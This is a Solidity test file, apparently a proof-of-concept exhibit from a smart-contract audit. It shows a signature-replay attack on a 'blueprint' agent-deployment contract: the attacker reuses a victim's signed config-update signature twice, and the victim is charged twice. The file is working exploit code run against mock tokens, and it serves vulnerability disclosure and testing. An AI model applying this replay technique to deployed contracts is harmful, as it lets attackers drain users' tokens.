// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L09b1_r3 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address victim;
    address attacker = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("replay_loss", 200e18);

        victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(attacker);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("replay-project");
        string memory prop = "base64Proposal";
        string memory url = "https://example.com";
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(pid, prop, address(0), url, address(mockToken));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        string memory newConfig = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, newConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 balBefore = mockToken.balanceOf(victim);
        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, newConfig, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, newConfig, sig);
        vm.stopPrank();
        uint256 balAfter = mockToken.balanceOf(victim);

        assertEq(balBefore - balAfter, 200e18, "victim was not double-charged by replay");
    }
}

